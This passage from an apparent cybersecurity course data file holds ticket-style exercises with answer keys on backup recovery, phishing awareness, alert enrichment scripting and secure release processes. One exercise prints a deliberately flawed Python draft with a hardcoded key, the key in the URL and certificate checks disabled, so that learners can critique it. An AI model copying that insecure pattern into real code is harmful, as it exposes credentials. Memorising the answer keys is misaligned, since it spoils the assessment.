          "Item | Where | Notes\nFile share and finance database | Production servers, 192.0.2.0/24 | Live data\nNightly copy of the file share | Second disk in the same server | Synchronised copy, overwritten nightly\nBackup server (bk01) | Same domain and VLAN as the servers | Managed by the domain admins group\nBackup repository | Disk on bk01, retention 7 days | One copy; delete rights for domain admins\nBackup encryption key | Stored on bk01 only | No other copy\nRestore test | Never done | Jobs show green",
      },
      {
        id: "targets",
        title: "Recovery targets and measurements",
        kind: "table",
        body:
          "System | RPO | RTO | Backup frequency | Measured restore\nFinance database | 1 hour | 4 hours | Hourly | 6 hours\nFile server | 24 hours | 2 days | Daily | 9 hours\nHR system | 4 hours | 8 hours | Nightly | 5 hours",
      },
      {
        id: "restore",
        title: "First restore test (the commands the team ran)",
        kind: "log",
        body:
          "restic -r /srv/example-backups snapshots\nrestic -r /srv/example-backups check\nrestic -r /srv/example-backups restore latest --target /tmp/restore-test --include /etc/example-app\ndiff -r /etc/example-app /tmp/restore-test/etc/example-app",
      },
    ],
    parts: [
      {
        id: "replication",
        kind: "single",
        lesson: 1,
        prompt: "Priya has been told the nightly copy of the file share to a second disk is a backup. What is the right answer?",
        options: [
          { id: "a", label: "It is a synchronised copy, not a backup: deletions and encryption are copied across, and there are no older versions to go back to" },
          { id: "b", label: "It is a full backup, because the data exists in two places" },
          { id: "c", label: "It is a backup as long as the second disk is a different brand" },
          { id: "d", label: "It is a backup, because ransomware cannot touch a second disk in the same server" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: replication is not backup. A copy that overwrites itself replicates bad changes within hours, whereas a backup keeps older versions. Ransomware operators also look for backup servers and credentials first (ATT&CK T1490, Inhibit System Recovery).",
      },
      {
        id: "layout",
        kind: "multi",
        lesson: 2,
        prompt: "Look at the current layout. Which problems does it have? Choose all that apply.",
        options: [
          { id: "samenet", label: "All the copies are on the same network, domain and admin group as production, so one compromised domain admin reaches everything" },
          { id: "retention", label: "Seven days of retention may be shorter than the time an attacker stays hidden, so every version could already be encrypted" },
          { id: "one", label: "There is one copy on one disk with no offsite or immutable copy, so the 3-2-1 rule is not met" },
          { id: "key", label: "The only copy of the encryption key is on the server being backed up and restored" },
          { id: "fine", label: "There is no problem, because the jobs show green" },
        ],
        answer: ["samenet", "retention", "one", "key"],
        explanation:
          "Lessons 2 and 4: 3-2-1 means three copies on two kinds of storage with one offsite, ideally with one immutable or offline. Retention should be longer than the time an attacker might stay hidden, and keys need a protected copy that does not depend on the system being restored. A green job only proves the job ran, not that anything can be restored (lesson 5).",
      },
      {
        id: "immutable",
        kind: "single",
        lesson: 2,
        prompt: "Which offsite design stops an attacker who has stolen administrator credentials from deleting the backups?",
        options: [
          { id: "a", label: "Object storage with object lock in compliance mode, with a retention period set by the business, so nobody can delete versions before it ends" },
          { id: "b", label: "A shared folder on another server in the same domain" },
          { id: "c", label: "A soft-delete or governance setting that an administrator can switch off" },
          { id: "d", label: "chattr +i on the backup files on the same server" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: immutable means the copy cannot be altered or deleted until retention ends, even by an administrator. Settings an administrator can turn off, and flags root can remove, are not true immutability.",
      },
      {
        id: "targets",
        kind: "table",
        lesson: 3,
        prompt: "Compare the measurements with the targets. What does each system achieve?",
        columns: ["System", "Result"],
        rows: [
          { id: "fin", label: "Finance database: RPO 1 hour, RTO 4 hours, hourly backup, measured restore 6 hours", cells: [{ id: "fin", column: "Result" }] },
          { id: "file", label: "File server: RPO 24 hours, RTO 2 days, daily backup, measured restore 9 hours", cells: [{ id: "file", column: "Result" }] },
          { id: "hr", label: "HR system: RPO 4 hours, RTO 8 hours, nightly backup, measured restore 5 hours", cells: [{ id: "hr", column: "Result" }] },
        ],
        options: [
          { id: "ok", label: "Meets both targets" },
          { id: "rto", label: "Misses the RTO (restore too slow)" },
          { id: "rpo", label: "Misses the RPO (backups not frequent enough)" },
        ],
        answer: { fin: "rto", file: "ok", hr: "rpo" },
        explanation:
          "Lesson 3: RPO is the most data the business can lose, so backups must be at least that frequent. RTO is the longest outage, so the measured restore must fit inside it. The finance database is backed up often enough but restores too slowly, and the HR system restores quickly but a nightly backup can lose up to a day of data against a 4-hour RPO. Raise gaps with the owner as something to fix or a risk to accept.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the restore order in sequence for a full recovery.",
        items: [
          { id: "file", label: "File server and other user-facing systems" },
          { id: "app", label: "The finance database and the applications that depend on it" },
          { id: "identity", label: "Identity (directory) and DNS" },
          { id: "clean", label: "Confirm the intruder's access is removed and the backup is clean" },
        ],
        answer: ["clean", "identity", "app", "file"],
        explanation:
          "Lessons 3 and 5: make sure the restore will not bring the attacker straight back, bring identity and DNS up first because everything else depends on them, then the critical systems the business ranks highest, and then the rest. Write the restore order down before you need it.",
      },
      {
        id: "protect",
        kind: "multi",
        lesson: 4,
        prompt: "Which changes protect the backup system and its credentials? Choose all that apply.",
        options: [
          { id: "domain", label: "Take the backup servers out of the main domain's admin group, so a domain admin cannot delete backups" },
          { id: "mfa", label: "Use unique credentials from a vault and MFA on the backup console" },
          { id: "writeonly", label: "Let the account that writes backups add data but not delete old versions, with deletion kept on a separate, tightly controlled account" },
          { id: "segment", label: "Place the backup network in its own segment and block remote administration from ordinary workstations" },
          { id: "keys", label: "Keep a protected copy of the encryption key somewhere that does not depend on the systems being restored" },
          { id: "reuse", label: "Reuse the domain admin password so staff only remember one" },
        ],
        answer: ["domain", "mfa", "writeonly", "segment", "keys"],
        explanation:
          "Lesson 4: treat the backup system like a domain controller. Separate its identity, use least privilege, MFA and segmentation, patch it, and keep the key copy separate. Also alert on failed jobs, jobs that suddenly shrink, retention changes and deletion requests.",
      },
      {
        id: "teststeps",
        kind: "order",
        lesson: 5,
        prompt: "Read the commands the team ran. Put a good restore test in order.",
        items: [
          { id: "record", label: "Record the date, what was restored, who did it, how long it took and what failed" },
          { id: "restore", label: "Restore a sample into an isolated folder or network" },
          { id: "list", label: "List the snapshots and check the repository's integrity" },
          { id: "compare", label: "Compare the restored data with the source and check it opens" },
          { id: "time", label: "Compare the measured time and data age with the RTO and RPO" },
        ],
        answer: ["list", "restore", "compare", "time", "record"],
        explanation:
          "Lesson 5: list the snapshots and check integrity first, restore somewhere isolated, check the result is complete and usable, measure the actual time against the targets, then record it so the board and the auditor can see that recovery works.",
      },
      {
        id: "isolated",
        kind: "single",
        lesson: 5,
        prompt: "After a real ransomware attack, the team wants to restore the encrypted server straight back onto the production network to save time. What should they do?",
        options: [
          { id: "a", label: "Restore into an isolated network first, confirm the backup is clean and the intruder's access is removed, and only then reconnect" },
          { id: "b", label: "Restore straight onto production, because speed matters most" },
          { id: "c", label: "Restore only the files, with no checks, because they were encrypted by the attack" },
          { id: "d", label: "Skip restoring, because backups cannot be trusted" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: restoring a system that carries malware, or before the intruder's access is removed, invites the same attack again. An isolated restore has no path to production, so a problem can be found before it spreads.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-awareness-and-culture",
    slug: "launch-an-awareness-programme",
    ticket: {
      id: "REQ-4065",
      title: "Launch an Awareness Programme",
      priority: "Normal",
      from: "Dana Whitfield, HR Manager",
      request:
        "Many staff clicked on a phishing test last month. Plan awareness training that helps rather than blames, and set measures so we can tell whether it works.",
      requirements: [
        "Use the evidence on this page: Dana's note, the draft year plan, the simulation results and the draft simulation plan.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: After the phishing test\n\nHi,\nThe security team ran a phishing test last month and 31 of our 140 people clicked. The managing director wants the names so the clickers can be \"dealt with\". I would rather help people than punish them, and I am worried that nobody will tell us the next time something looks wrong. We have an annual compliance course and a budget for a little more. Please plan the next twelve months and tell me how we will know it is working.\nThanks, Dana",
      },
      {
        id: "plan",
        title: "Draft year plan",
        kind: "note",
        body:
          "Programme goal: 100% of staff complete the annual course\nFormat: one 90-minute slide deck with a 40-question quiz in January\nTopics: every attack type in one session\nOnboarding: none\nRole-based training: none\nReporting: email the IT mailbox (no report button; the mailbox is read on Fridays)\nOwner: nobody named yet",
      },
      {
        id: "results",
        title: "Phishing test results",
        kind: "table",
        body:
          "Measure | Value\nStaff who received the message | 140\nStaff who clicked the link | 31\nStaff who reported it | 4\nMedian time to first report | 6 hours\nLure used | \"Your bonus statement is ready\"\nReal suspicious emails reported last quarter | 9",
      },
      {
        id: "simplan",
        title: "Draft simulation plan",
        kind: "note",
        body:
          "Audience: all staff, plus the three contractors and the supplier contacts on the mailing list\nLure: \"Redundancy consultation: confirm your details\"\nHelpdesk and security team: not told in advance\nAfter a click: nothing shown\nResults: names and department posted on the intranet\nHow reports are handled: not decided",
      },
    ],
    parts: [
      {
        id: "can",
        kind: "single",
        lesson: 1,
        prompt: "The managing director asks whether training will \"fix the human problem\". Which answer is accurate?",
        options: [
          { id: "a", label: "Training reduces risk but cannot remove it, so it must be backed by technical controls such as email filtering and MFA that catch what people miss." },
          { id: "b", label: "Yes: once everyone has completed the course, technical controls are no longer needed." },
          { id: "c", label: "No: awareness training has no effect on behaviour, so the budget should go elsewhere." },
          { id: "d", label: "Yes, as long as the course is run every month." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: awareness is one control among many. Tired, rushed or targeted people still make mistakes, so defence in depth applies to people too.",
      },
      {
        id: "goals",
        kind: "multi",
        lesson: 1,
        prompt: "Which goals for the programme are behaviours Dana can observe? Choose all that apply.",
        options: [
          { id: "reports", label: "More suspicious emails are reported each month" },
          { id: "mfa", label: "Fewer people approve an MFA prompt they did not start" },
          { id: "sharing", label: "Fewer sensitive files are shared outside the company" },
          { id: "complete", label: "100% of staff complete the annual course" },
          { id: "aware", label: "Everyone is more aware of security" },
        ],
        answer: ["reports", "mfa", "sharing"],
        explanation:
          "Lesson 1: set goals as behaviours you can observe. Completion is an activity, and \"more aware\" cannot be seen or counted.",
      },
      {
        id: "design",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes make the draft year plan better? Choose all that apply.",
        options: [
          { id: "micro", label: "Replace the 90-minute deck with short topics of a few minutes, repeated through the year" },
          { id: "action", label: "Teach what to do (\"hover over the sender, and if unsure, click Report\") rather than only what to fear" },
          { id: "onboard", label: "Add a short security briefing for new starters in their first week" },
          { id: "role", label: "Add a short extra module for finance and for administrators" },
          { id: "quiz", label: "Add more trivia questions to the quiz" },
          { id: "fear", label: "Open with shocking breach stories so people take it seriously" },
        ],
        answer: ["micro", "action", "onboard", "role"],
        explanation:
          "Lesson 2: keep it short and spaced, tell people what to do, brief new starters and give exposed roles extra training. Trivia and fear do not change behaviour.",
      },
      {
        id: "calendar",
        kind: "table",
        lesson: 2,
        prompt: "Match each quarter's topic to the control that must back it up.",
        columns: ["Topic", "Backed by"],
        rows: [
          { id: "phish", label: "Q1: spotting and reporting phishing", cells: [{ id: "phish", column: "Backed by" }] },
          { id: "mfa", label: "Q2: passwords, MFA and approval fatigue", cells: [{ id: "mfa", column: "Backed by" }] },
          { id: "data", label: "Q3: handling sensitive data and sharing", cells: [{ id: "data", column: "Backed by" }] },
          { id: "remote", label: "Q4: working away from the office", cells: [{ id: "remote", column: "Backed by" }] },
        ],
        options: [
          { id: "button", label: "A one-click report button and someone who answers the reports" },
          { id: "manager", label: "A password manager and MFA enforced for everyone" },
          { id: "classification", label: "Data classification labels" },
          { id: "vpn", label: "A VPN and encrypted laptops" },
          { id: "poster", label: "A longer annual quiz" },
        ],
        answer: { phish: "button", mfa: "manager", data: "classification", remote: "vpn" },
        explanation:
          "Lesson 2: pair every topic with a control that makes the safe action easy. This matches the example year plan: report button, password manager and MFA, data classification, VPN and device encryption.",
      },
      {
        id: "simfix",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes make the draft simulation plan fair and safe? Choose all that apply.",
        options: [
          { id: "audience", label: "Send only to our own staff, never to contractors' outside addresses or supplier contacts" },
          { id: "lure", label: "Replace the redundancy lure with a realistic one such as a parcel delivery notice or a shared-document request" },
          { id: "inform", label: "Tell the helpdesk and security team in advance so they do not treat it as a real incident" },
          { id: "landing", label: "Show a short, friendly page after a click that explains what to look for" },
          { id: "private", label: "Report results by department, never by name" },
          { id: "names", label: "Keep posting names so people take it seriously" },
        ],
        answer: ["audience", "lure", "inform", "landing", "private"],
        explanation:
          "Lesson 3: use fair lures, test only your own organisation, brief the teams who will see the reports, teach at the moment of the click and keep individual results private. A wall of shame teaches people to hide mistakes.",
      },
      {
        id: "headline",
        kind: "single",
        lesson: 4,
        prompt: "Of the simulation results, which measure should Dana lead with when reporting progress to leadership?",
        options: [
          { id: "a", label: "The report rate and time to report: only 4 of 140 reported it, and the first report took 6 hours." },
          { id: "b", label: "The click rate alone: 31 of 140." },
          { id: "c", label: "The number of staff who received the message." },
          { id: "d", label: "The number of people who completed the annual course." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: report rate and time to report matter more than click rate, because a report lets the security team remove the message for everyone. Delivery and completion counts are activity metrics.",
      },
      {
        id: "metrics",
        kind: "table",
        lesson: 4,
        prompt: "Classify each measure as an activity, behaviour or outcome metric.",
        columns: ["Measure", "Type"],
        rows: [
          { id: "sent", label: "Courses assigned to staff this year", cells: [{ id: "sent", column: "Type" }] },
          { id: "reported", label: "Share of simulated phishing reported within an hour", cells: [{ id: "reported", column: "Type" }] },
          { id: "incidents", label: "Incidents caused by user error this quarter", cells: [{ id: "incidents", column: "Type" }] },
          { id: "enrol", label: "Users enrolled in MFA", cells: [{ id: "enrol", column: "Type" }] },
        ],
        options: [
          { id: "activity", label: "Activity metric: what we did" },
          { id: "behaviour", label: "Behaviour metric: what people do" },
          { id: "outcome", label: "Outcome metric: linked to risk" },
          { id: "none", label: "Not a useful measure of the programme" },
        ],
        answer: { sent: "activity", reported: "behaviour", incidents: "outcome", enrol: "behaviour" },
        explanation:
          "Lesson 4: activity metrics count what you did, behaviour metrics show what people do (reporting, MFA enrolment) and outcome metrics link to risk, such as incidents caused by user error.",
      },
      {
        id: "baseline",
        kind: "single",
        lesson: 4,
        prompt: "How should Dana set the targets for the year?",
        options: [
          { id: "a", label: "Use the test results as the baseline, then measure at fixed intervals and state the target as a trend, such as reports within an hour rising each quarter." },
          { id: "b", label: "Declare the programme a success if the click rate is lower after the first quarter." },
          { id: "c", label: "Wait until the end of the year and then count completions." },
          { id: "d", label: "Compare each department's click rate and rank them." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: set a baseline before training, compare like with like at fixed intervals and aim for a trend. One good quarter or a departmental league table hides noise and unfair comparisons.",
      },
      {
        id: "culture",
        kind: "order",
        lesson: 5,
        prompt: "Put the steps in order for building a reporting culture, starting from Dana's problem that few people reported the test.",
        items: [
          { id: "button", label: "Add one report button and promise a reply within a working day" },
          { id: "safe", label: "Tell leaders and managers that honest mistakes will not be punished" },
          { id: "test", label: "Report a harmless message yourself and time how long it takes to get a reply" },
          { id: "loop", label: "Close the loop: tell each reporter what happened because of their report" },
          { id: "share", label: "Share anonymous stories of good catches in newsletters and meetings" },
        ],
        answer: ["safe", "button", "test", "loop", "share"],
        explanation:
          "Lesson 5: psychological safety is the foundation, then make reporting effortless, test your own reporting path before encouraging more reports, close the loop with feedback and thank people in general terms.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "python-for-security-automation",
    slug: "build-an-alert-enrichment-script",
    ticket: {
      id: "REQ-4046",
      title: "Build an Alert Enrichment Script",
      priority: "Normal",
      from: "Priya Nair, SOC Shift Lead",
      request:
        "Analysts look up each alert's IP address and user by hand. Review the first draft of our enrichment script and say what has to change before it goes into the SOAR platform.",
      requirements: [
        "Use the evidence on this page: Priya's note, the draft script, the reputation API's replies and the platform notes.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: Enrichment draft\n\nHi,\nA contractor wrote enrich.py last week. It works on his laptop, but I would not put it near the SOAR platform yet. It has a key in it, it stops on some alerts, and nobody has tested it. Please tell us what to fix first. We only want it to look things up for now; no blocking and no disabling accounts.\nThanks, Priya",
      },
      {
        id: "draft",
        title: "enrich.py (draft, excerpt)",
        kind: "log",
        body:
          "01  import requests\n02  API_KEY = \"k_live_9f2c41d7\"\n03\n04  def enrich(alert):\n05      url = \"https://intel.example.com/api/v1/ip/\" + alert[\"src_ip\"] + \"?key=\" + API_KEY\n06      r = requests.get(url, verify=False)\n07      data = r.json()\n08      alert[\"reputation\"] = data[\"result\"][\"score\"]\n09      return alert\n10\n11  for alert in alerts:\n12      enrich(alert)",
      },
      {
        id: "replies",
        title: "Replies seen while testing against the vendor's sandbox",
        kind: "table",
        body:
          "Alert | src_ip | HTTP status | Body\nA-1042 | 198.51.100.25 | 200 | {\"result\": {\"score\": 82, \"country\": \"NL\"}}\nA-1043 | 198.51.100.30 | 200 | {\"result\": {\"country\": \"US\"}}\nA-1044 | 10.20.4.17 | 404 | {\"error\": \"not found\"}\nA-1045 | 198.51.100.41 | 429 | {\"error\": \"rate limit\"}  (header Retry-After: 30)\nA-1046 | (missing) | - | -",
      },
      {
        id: "platform",
        title: "Notes from the SOAR administrator",
        kind: "note",
        body:
          "The platform runs the script as an action on every new alert, retries a failed action once, and keeps a credential store for API keys. The vendor allows 60 lookups a minute per key and the SOC sees about 40 alerts a minute at peak. Many alerts repeat the same few addresses. Playbook steps read the action's JSON output to decide what to do next.",
      },
    ],
    parts: [
      {
        id: "problems",
        kind: "multi",
        lesson: 1,
        prompt: "Which lines of the draft are problems for a script that calls a REST API? Choose all that apply.",
        options: [
          { id: "key", label: "Line 2: the API key is written into the script" },
          { id: "url", label: "Line 5: the key is sent in the URL" },
          { id: "verify", label: "Line 6: certificate checking is turned off with verify=False" },
          { id: "timeout", label: "Line 6: the request has no timeout and the status code is never checked" },
          { id: "https", label: "Line 5: the URL starts with https" },
          { id: "import", label: "Line 1: the script uses the requests library" },
        ],
        answer: ["key", "url", "verify", "timeout"],
        explanation:
          "Lessons 1 and 4: keys do not belong in code or in URLs (URLs end up in logs), certificate checking stays on, and every call needs a timeout and a status check. HTTPS and a well-known library are what you want.",
      },
      {
        id: "fix-call",
        kind: "single",
        lesson: 1,
        prompt: "Which version of the call is closest to what the lesson recommends?",
        options: [
          { id: "a", label: "Send the key in an Authorization header, set a connect and read timeout, keep certificate checking on and call raise_for_status()" },
          { id: "b", label: "Keep the key in the URL but wrap the call in try and except so errors are hidden" },
          { id: "c", label: "Set verify=False only for the vendor's domain so the certificate warnings stop" },
          { id: "d", label: "Remove the key and call the API without authentication" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: send credentials in a header, set a timeout, leave certificate checking on, and check the status code so an error page is never parsed as data.",
      },
      {
        id: "replies-table",
        kind: "table",
        lesson: 2,
        prompt: "What should the script do with each reply? Pick an action for every cell.",
        columns: ["Action"],
        rows: [
          { id: "a1043", label: "A-1043: 200, but there is no score", cells: [{ id: "a1043", column: "Action" }] },
          { id: "a1044", label: "A-1044: 10.20.4.17, a private address", cells: [{ id: "a1044", column: "Action" }] },
          { id: "a1045", label: "A-1045: 429 with Retry-After: 30", cells: [{ id: "a1045", column: "Action" }] },
          { id: "a1046", label: "A-1046: the alert has no src_ip", cells: [{ id: "a1046", column: "Action" }] },
        ],
        options: [
          { id: "get", label: "Read the field with .get(), record the reputation as empty and keep the country" },
          { id: "internal", label: "Never send it to the outside service; look it up in internal sources instead" },
          { id: "wait", label: "Wait the time the header gives, then retry a limited number of times" },
          { id: "error", label: "Record an enrichment error on the alert and carry on with the others" },
          { id: "crash", label: "Let the script stop so someone notices" },
        ],
        answer: { a1043: "get", a1044: "internal", a1045: "wait", a1046: "error" },
        explanation:
          "Lessons 2 to 4: a missing field is expected, so use .get() instead of data[\"result\"][\"score\"]. Private addresses and internal names stay inside the company. A 429 means slow down and retry with a limit, and one bad alert must not stop the rest.",
      },
      {
        id: "enrichment-shape",
        kind: "single",
        lesson: 2,
        prompt: "Line 8 writes alert[\"reputation\"] onto the alert it was given. What is the better design?",
        options: [
          { id: "a", label: "Copy the alert and add the results under an enrichment key, with the source and the time of each lookup" },
          { id: "b", label: "Overwrite the alert's own fields so analysts see only one value" },
          { id: "c", label: "Leave the score out unless it is above 80" },
          { id: "d", label: "Store the score as the alert's severity" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: keep the original alert unchanged, put enrichment under its own key, and record where and when each value came from. A score informs the analyst; it does not decide anything.",
      },
      {
        id: "tests",
        kind: "multi",
        lesson: 3,
        prompt: "Which tests belong in the first test file? Choose all that apply.",
        options: [
          { id: "private", label: "A private address is never sent to the outside service" },
          { id: "garbage", label: "A value that is not an IP address is rejected" },
          { id: "missing", label: "A reply with no score still produces an enriched alert" },
          { id: "limit", label: "A 429 and a timeout are handled and do not stop the other alerts" },
          { id: "live", label: "A test that calls the live service with the production key" },
          { id: "happy", label: "Only the case where everything works" },
        ],
        answer: ["private", "garbage", "missing", "limit"],
        explanation:
          "Lesson 3: test the normal case and the bad ones (missing field, 404, 429, timeout, invalid address) using saved sample replies or a mock. Tests never call the real service or use a real key.",
      },
      {
        id: "secrets-limits",
        kind: "multi",
        lesson: 4,
        prompt: "The platform allows 60 lookups a minute and the SOC peaks at 40 alerts a minute, but a lot of addresses repeat. Which changes help? Choose all that apply.",
        options: [
          { id: "cache", label: "Cache the answer for an address for a few minutes so repeats cost no lookup" },
          { id: "backoff", label: "Retry on 429 and 5xx with a wait that grows, and stop after a few tries" },
          { id: "store", label: "Move the key to the platform's credential store and give it read-only access" },
          { id: "rotate", label: "Revoke the key that is already in the draft, because it has been shared and must be treated as leaked" },
          { id: "loop", label: "Retry immediately in a tight loop until the call succeeds" },
          { id: "second", label: "Create a second key with full permissions so one script can use both" },
        ],
        answer: ["cache", "backoff", "store", "rotate"],
        explanation:
          "Lesson 4: cache what has not changed, retry politely with a limit, keep secrets in a store with least privilege, and revoke and replace a key that has been exposed. A tight retry loop makes the limit worse.",
      },
      {
        id: "packaging",
        kind: "multi",
        lesson: 5,
        prompt: "Which are the right packaging choices for the SOAR platform? Choose all that apply.",
        options: [
          { id: "function", label: "A function that takes an address and returns a dictionary, so the platform handles the alert" },
          { id: "json", label: "JSON output with a clear status field, so later playbook steps can decide what to do" },
          { id: "pin", label: "Pinned versions in requirements.txt, and the tests run before each deployment" },
          { id: "readme", label: "A README that names the owner and says what the errors mean" },
          { id: "block", label: "Blocking addresses automatically when the score is high, with no approval step" },
          { id: "float", label: "Unpinned dependencies so the script always uses the newest libraries" },
        ],
        answer: ["function", "json", "pin", "readme"],
        explanation:
          "Lesson 5: give the platform clear inputs and outputs, pin dependencies, test before deploying and document an owner. Start read-only and add a human approval step before anything that changes a system.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 3,
        prompt: "Put the work on the draft in a sensible order.",
        items: [
          { id: "package", label: "Package it for the platform with pinned dependencies, structured output and a README, then run the tests in the pipeline" },
          { id: "revoke", label: "Revoke the exposed key and put a new read-only key in the credential store" },
          { id: "tests", label: "Write tests for the bad cases, using saved replies and no live calls" },
          { id: "rewrite", label: "Rewrite the call with a header, a timeout, a status check and .get(), and split it into small functions" },
          { id: "approve", label: "Review the change like any other code, then start read-only and add an approval step before any action that changes something" },
        ],
        answer: ["revoke", "rewrite", "tests", "package", "approve"],
        explanation:
          "Lessons 1 to 5: a leaked key comes first, then fix and split the code, test it, package it, and review it before it runs with real access.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "secure-software-development",
    slug: "add-security-to-our-release-process",
    ticket: {
      id: "CHG-4043",
      title: "Add Security to Our Release Process",
      priority: "Normal",
      from: "Tomas Novak, Web Team Lead, Northwind Dental Group",
      request:
        "Developers ship weekly with no security checks. Add practical, low-friction security steps to the process.",
      requirements: [
        "Use the evidence on this page: Tomas's note, the current process, the data flow of the booking login and the tools shortlist.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Tomas's note",
        kind: "email",
        body:
          "Subject: Weekly releases and security\n\nWe ship the patient booking site every Friday. Today the only security step is one penetration test a year. Last month a developer committed a test key by mistake, and a customer told us an error page showed a database error. I do not want to slow the team down. Please propose checks for each stage, and tell us what should actually stop a release.\nThanks, Tomas",
      },
      {
        id: "process",
        title: "Current process",
        kind: "table",
        body:
          "Stage         What happens today\nRequirements  Product owner writes stories; no security wording\nDesign        Whiteboard sketch, not kept\nCoding        Two developers; changes merged without review when in a hurry\nTesting       Unit tests only\nRelease       Friday deploy by hand from a laptop",
      },
      {
        id: "flow",
        title: "Data flow: booking login",
        kind: "note",
        body:
          "Patient browser --(HTTPS, across the internet trust boundary)--> web server 198.51.100.20\nWeb server --(across the internal trust boundary)--> database 198.51.100.30 (patient records)\nProposed threats raised in the workshop:\nT1  Someone logs in as another patient using a stolen password\nT2  Someone changes a booking's appointment time in transit or in the database\nT3  A patient claims they never cancelled an appointment and there is no record\nT4  The login error text reveals whether an email address is registered\nT5  Thousands of login requests make the site unavailable\nT6  A normal patient account reaches the staff admin page by changing the URL",
      },
      {
        id: "tools",
        title: "Tools the team shortlisted",
        kind: "table",
        body:
          "Tool or check          What it is\nSemgrep                Reads source code for risky patterns\nnpm audit / pip-audit  Lists known-vulnerable packages\nGitleaks               Looks for keys and tokens in the repository and its history\nOWASP ZAP baseline     Sends requests to a running test copy of the site\nPenetration test       Yearly, human-led, by an outside firm",
      },
    ],
    parts: [
      {
        id: "stages",
        kind: "table",
        lesson: 1,
        prompt: "Map one typical security activity to each stage of the release process.",
        columns: ["Stage", "Activity"],
        rows: [
          { id: "req", label: "Requirements", cells: [{ id: "req", column: "Activity" }] },
          { id: "design", label: "Design", cells: [{ id: "design", column: "Activity" }] },
          { id: "coding", label: "Coding", cells: [{ id: "coding", column: "Activity" }] },
          { id: "testing", label: "Testing", cells: [{ id: "testing", column: "Activity" }] },
          { id: "release", label: "Release", cells: [{ id: "release", column: "Activity" }] },
        ],
        options: [
          { id: "reqs", label: "Write testable security requirements" },
          { id: "threat", label: "Threat modelling" },
          { id: "review", label: "Secure coding standard and code review" },
          { id: "scan", label: "SAST, DAST and dependency checks" },
          { id: "sign", label: "Signing and configuration checks with an approved change" },
        ],
        answer: { req: "reqs", design: "threat", coding: "review", testing: "scan", release: "sign" },
        explanation:
          "Lesson 1: each stage has a typical activity: requirements get security requirements, design gets threat modelling, coding gets standards and review, testing gets SAST, DAST and dependency checks, and release gets signing, configuration checks and an approved change. Record who does each and what evidence it leaves.",
      },
      {
        id: "shiftleft",
        kind: "single",
        lesson: 1,
        prompt: "Tomas asks whether moving the yearly penetration test earlier would be enough. What is the best answer?",
        options: [
          { id: "a", label: "Yes; a penetration test is the only security activity a team needs" },
          { id: "b", label: "No; shift left by adding cheap checks to design, coding and testing where fixes cost least, and keep later checks such as testing and monitoring too" },
          { id: "c", label: "No; drop all testing after release because earlier checks cover everything" },
          { id: "d", label: "Yes, but only if the security team owns the whole process alone" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a penetration test as the only activity, just before launch, is a common mistake. Shift left means earlier checks where problems are cheapest to fix, not dropping later ones, and security is a shared job.",
      },
      {
        id: "stride",
        kind: "table",
        lesson: 2,
        prompt: "Classify each threat from the workshop with a STRIDE type.",
        columns: ["Threat", "STRIDE type"],
        rows: [
          { id: "t1", label: "T1: someone logs in as another patient using a stolen password", cells: [{ id: "t1", column: "STRIDE type" }] },
          { id: "t2", label: "T2: a booking's time is changed in transit or in the database", cells: [{ id: "t2", column: "STRIDE type" }] },
          { id: "t3", label: "T3: a patient denies cancelling and there is no record", cells: [{ id: "t3", column: "STRIDE type" }] },
          { id: "t4", label: "T4: the login error reveals whether an email is registered", cells: [{ id: "t4", column: "STRIDE type" }] },
          { id: "t5", label: "T5: floods of login requests make the site unavailable", cells: [{ id: "t5", column: "STRIDE type" }] },
          { id: "t6", label: "T6: a patient account reaches the staff admin page by changing the URL", cells: [{ id: "t6", column: "STRIDE type" }] },
        ],
        options: [
          { id: "S", label: "Spoofing" },
          { id: "T", label: "Tampering" },
          { id: "R", label: "Repudiation" },
          { id: "I", label: "Information disclosure" },
          { id: "D", label: "Denial of service" },
          { id: "E", label: "Elevation of privilege" },
        ],
        answer: { t1: "S", t2: "T", t3: "R", t4: "I", t5: "D", t6: "E" },
        explanation:
          "Lesson 2: spoofing pretends to be someone else, tampering changes data, repudiation denies an action with no proof, information disclosure leaks data, denial of service removes availability, and elevation of privilege gains rights not granted.",
      },
      {
        id: "requirement",
        kind: "single",
        lesson: 2,
        prompt: "Which is a proper security requirement for threat T4?",
        options: [
          { id: "a", label: "The login must be secure" },
          { id: "b", label: "The login returns the same error text and similar timing whether the email or the password is wrong" },
          { id: "c", label: "Developers should think about errors" },
          { id: "d", label: "No error messages are ever shown to anyone" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: a requirement states what the system must do in a way that can be checked, and the lesson's login example uses identical error text for a wrong user or wrong password. \"Must be secure\" cannot be tested.",
      },
      {
        id: "reviewchecks",
        kind: "multi",
        lesson: 3,
        prompt: "Choose the checks to add to the pull request template for code review.",
        options: [
          { id: "input", label: "Is input validated on the server, and are database queries parameterised?" },
          { id: "access", label: "Is access checked on the server for every request, not just by hiding a button?" },
          { id: "secrets", label: "Are secrets absent from the code and the logs?" },
          { id: "errors", label: "Do errors fail safely, with a generic message to the user and detail in the log?" },
          { id: "style", label: "Only whether the code style matches the team's formatting" },
        ],
        answer: ["input", "access", "secrets", "errors"],
        explanation:
          "Lesson 3: the short checklist is input validation, access checks, no secrets, error handling and nothing sensitive logged. Reviewing only style and logic and skipping security is a listed mistake, and fixes the database-error page Tomas described.",
      },
      {
        id: "tools",
